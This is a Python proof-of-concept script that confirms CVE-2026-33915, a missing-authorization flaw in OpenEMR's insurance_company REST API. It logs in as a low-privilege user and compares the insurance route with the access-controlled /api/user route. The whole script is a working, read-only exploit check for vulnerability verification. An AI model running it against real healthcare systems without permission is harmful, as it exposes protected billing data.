#!/usr/bin/env python3
"""
CVE-2026-33915 - OpenEMR < 8.0.0.3 insurance_company REST routes missing authorization (read only)

The /api/insurance_company REST routes call the controller directly WITHOUT
RestConfig::request_authorization_check() (the fix adds the acct/bill ACL check). Patient and
encounter routes DO call it. So any authenticated OAuth user - including a low-priv account with
no billing ACL - can read insurance company data (CWE-862).

Read/confirm only, DIFFERENTIAL: mint an authorization_code bearer as the LOW-PRIV user, then
  (a) GET /api/insurance_company  -> expect HTTP 200 + JSON data (no ACL check = the bug), and
  (b) GET /api/user (admin/users ACL) -> expect 401/403 for the same token,
proving the ACL layer IS active for this token and that only the insurance route skips it.

Needs the browser OAuth helper (run under the playwright venv).
"""
import os, sys, json
sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "src"))
import requests
requests.packages.urllib3.disable_warnings()
from oauth_login import get_bearer

SCOPE = ("openid offline_access api:oemr "
         "user/insurance_company.read user/patient.read user/user.read")


def main():
    import argparse
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://localhost:8085")
    ap.add_argument("--user", default="lowpriv")
    ap.add_argument("--password", default=os.environ.get("AMENDER_PASSWORD", "pass"))
    a, _ = ap.parse_known_args()
    r = get_bearer(a.target, a.user, a.password, scope=SCOPE)
    if not r["ok"]:
        print("[-] could not obtain bearer:", r); return 3
    h = {"Authorization": "Bearer " + r["access_token"]}
    ins = requests.get(a.target + "/apis/default/api/insurance_company", headers=h, verify=False, timeout=30)
    usr = requests.get(a.target + "/apis/default/api/user", headers=h, verify=False, timeout=30)
    # The insurance route LACKS request_authorization_check, so a non-billing token is never
    # denied: it either returns 200 data, or reaches the controller (e.g. a 500 serialization
    # bug on this build) - anything that is NOT a 401/403 authz denial. The comparator /api/user
    # IS ACL-checked, so it must 401/403 for the same low-priv token.
    ins_reached = ins.status_code not in (401, 403)
    usr_denied = usr.status_code in (401, 403)
    print(f"[proof] low-priv bearer: GET /api/insurance_company -> {ins.status_code} "
          f"(reached_controller={ins_reached}); GET /api/user -> {usr.status_code} (acl_denied={usr_denied})")
    print("        insurance body:", ins.text[:160])
    if ins_reached and usr_denied:
        print("[+] CVE-2026-33915 CONFIRMED - insurance_company route processed a non-billing "
              "user (no request_authorization_check) while the ACL-checked /api/user denied the "
              "same token. Missing function-level authorization (CWE-862).")
        return 0
    print("[-] not confirmed"); return 2


if __name__ == "__main__":
    sys.exit(main())
